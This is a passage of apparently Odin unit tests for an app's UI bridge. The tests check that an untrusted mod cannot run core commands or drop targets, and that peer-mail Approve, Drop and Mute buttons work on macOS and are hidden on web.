	m_rest := proof_find(tree, "m_restart")
	if !testing.expect(t, u_insp != 0 && u_rest != 0 && m_insp != 0 && m_rest != 0, "all probe buttons rendered") do return

	// uit_trusted distinguishes .User (true) from .Mod (false).
	testing.expect(t, uit_trusted(tree, &tree.nodes[u_insp]), ".User node is uit_trusted")
	testing.expect(t, !uit_trusted(tree, &tree.nodes[m_insp]), ".Mod node is NOT uit_trusted")

	// .User native action (inspect_ui) and intent-dispatched restricted core command (restart_session) both run.
	act_before := len(proof_actions_ran)
	testing.expect(t, proof_click(&b, tree.nodes[u_insp].id), "user inspect_ui click")
	testing.expect_value(t, len(proof_actions_ran), act_before + 1)
	testing.expect_value(t, proof_actions_ran[len(proof_actions_ran) - 1], "inspect_ui")
	testing.expect(t, proof_click(&b, tree.nodes[u_rest].id), "user restart_session intent click")
	testing.expect_value(t, proof_ran("restart_session"), 1)

	// .Mod native action (inspect_ui) is strictly refused; .Mod core command never runs restart_session.
	proof_frame(t, &b, "after user")
	tree = ui_bridge_tree(&b)
	act_before = len(proof_actions_ran)
	testing.expect(t, proof_click(&b, proof_id(tree, "m_inspect")), "mod inspect_ui click")
	testing.expect_value(t, len(proof_actions_ran), act_before)
	testing.expect(t, proof_has_diag(&b, "", 0, "may not run the window's inspect_ui"), "mod native inspect_ui refused")
	proof_frame(t, &b, "after mod native")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_click(&b, proof_id(tree, "m_restart")), "mod restart_session click")
	testing.expect_value(t, proof_ran("restart_session"), 1) // unchanged — mod never runs core commands

	// Direct dispatch checks: .Mod refused on .Command route and .Drop; web platform still refuses .User .Drop.
	cmd_ok, cmd_why := ui_bridge_dispatch(&b, {route = .Command, kind = .Core, trust = .Mod, provider = "evilmod", event = .Press, action_id = "restart_session", args = `{"session":5}`})
	testing.expectf(t, !cmd_ok && cmd_why != "", "mod .Command route refused: %s", cmd_why)
	drop_ok, drop_why := ui_bridge_dispatch(&b, {route = .Event, kind = .Intent, trust = .Mod, provider = "evilmod", event = .Drop, value = `{"paths":[]}`})
	testing.expectf(t, !drop_ok && strings.contains(drop_why, "not a local drop target"), "mod drop target refused: %s", drop_why)
	saved_plat := b.cfg.platform
	b.cfg.platform = "web"
	web_drop_ok, web_drop_why := ui_bridge_dispatch(&b, {route = .Event, kind = .Intent, trust = .User, provider = "user", event = .Drop, value = `{"paths":[]}`})
	b.cfg.platform = saved_plat
	testing.expectf(t, !web_drop_ok && strings.contains(web_drop_why, "not a local drop target"), "web platform still refuses local drop: %s", web_drop_why)
}

// Wave 2 PR 6 end-to-end window bridge proof: State.peer_notices / Tab.peer_muted -> ui_view_json ->
// work.lua / inspector.lua / tab_strip.lua -> ui_tree -> ui_bridge_dispatch -> Peer_Approve / Peer_Drop / Peer_Set_Mute.
@(test)
peer_ui_bridge_dispatch_macos_vs_web :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	// Session 5 (open_sessions[1])'s first tab (id 7) is a running local Pi tab in project 1 (.Projects).
	tab7 := &s.open_sessions[1].tabs[0]
	tab7.peer_notices = make([dynamic]core.Peer_Mail_Notice, context.temp_allocator)
	append(&tab7.peer_notices, core.Peer_Mail_Notice{
		mail_id = "pm_101", ask_id = "pa_101", from_tab = 42, from_harness = "claude",
		from_title = "Reviewer", awaiting = true, bytes = 192,
	})
	append(&tab7.peer_notices, core.Peer_Mail_Notice{
		mail_id = "pm_102", ask_id = "", from_tab = 43, from_harness = "codex",
		from_title = "Codex", awaiting = false, bytes = 512,
	})

	@(static) peer_cmds: [dynamic]string
	peer_cmds = make([dynamic]string, context.temp_allocator)
	record_peer :: proc(cmd: core.Command) -> core.Result {
		#partial switch c in cmd {
		case core.Peer_Approve:  append(&peer_cmds, fmt.tprintf("peer_approve:%s", c.mail_id))
		case core.Peer_Drop:     append(&peer_cmds, fmt.tprintf("peer_drop:%s", c.mail_id))
		case core.Peer_Set_Mute: append(&peer_cmds, fmt.tprintf("peer_set_mute:%d:%v", c.tab_id, c.muted))
		}
		return {ok = true}
	}

	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !testing.expectf(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, profile = uilua.PROFILE_DESKTOP, platform = "macos", run = record_peer}), "bridge init: %v", b.host.diags[:]) do return
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "peer macos")
	proof_frame(t, &b, "peer macos settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil) do return

	find_under :: proc(tr: ^uiir.Tree, parent, key: string) -> uiir.Node_Id {
		for n, i in tr.nodes do if uiir.str_get(tr, n.key) == key {
			for p := n.parent; p != 0; p = tr.nodes[p].parent do if uiir.str_get(tr, tr.nodes[p].key) == parent do return n.id
		}
		return 0
	}

	app_id := find_under(tree, "peer_notice:pm_101", "peer_approve")
	drop_id := find_under(tree, "peer_notice:pm_102", "peer_drop")
	testing.expect(t, find_under(tree, "deckhand.work", "tab_tools") == 0, "work bar omits tab_tools for normal running agent tab")
	mute_id := find_under(tree, "deckhand.inspector", "peer_mute")
	if !testing.expect(t, app_id != 0 && drop_id != 0 && mute_id != 0, "peer Approve, Drop, and Inspector Mute rendered through live bridge") do return
	testing.expect(t, find_under(tree, "peer_notice:pm_102", "peer_approve") == 0, "queued notice has no Approve")

	testing.expect(t, proof_click(&b, app_id), "click Approve")
	testing.expect(t, proof_click(&b, drop_id), "click Drop")
	testing.expect(t, proof_click(&b, mute_id), "click Mute toggle")
	testing.expect_value(t, len(peer_cmds), 3)
	if len(peer_cmds) == 3 {
		testing.expect_value(t, peer_cmds[0], "peer_approve:pm_101")
		testing.expect_value(t, peer_cmds[1], "peer_drop:pm_102")
		testing.expect_value(t, peer_cmds[2], "peer_set_mute:7:true")
	}

	// Web platform renders read-only notice badges without any active peer_* buttons.
	bw: UI_Host_Bridge
	defer ui_bridge_destroy(&bw)
	if !testing.expectf(t, ui_bridge_init(&bw, {ui_dir = PROOF_UI_DIR, profile = uilua.PROFILE_DESKTOP, platform = "web", run = record_peer}), "web bridge init: %v", bw.host.diags[:]) do return
	ui_bridge_sync_views(&bw, &s)
	proof_frame(t, &bw, "peer web")
	wtree := ui_bridge_tree(&bw)
	if testing.expect(t, wtree != nil) {
		testing.expect(t, find_under(wtree, "peer_notice:pm_101", "peer_manage_mac") != 0, "web shows Manage on Mac")
		testing.expect(t, find_under(wtree, "peer_notice:pm_101", "peer_approve") == 0, "web omits Approve")
		testing.expect(t, find_under(wtree, "peer_notice:pm_102", "peer_drop") == 0, "web omits Drop")
		testing.expect(t, find_under(wtree, "deckhand.work", "tab_tools") == 0, "web work bar omits tab_tools")
		testing.expect(t, find_under(wtree, "deckhand.inspector", "peer_mute") == 0, "web omits active Inspector Mute toggle")
	}
}
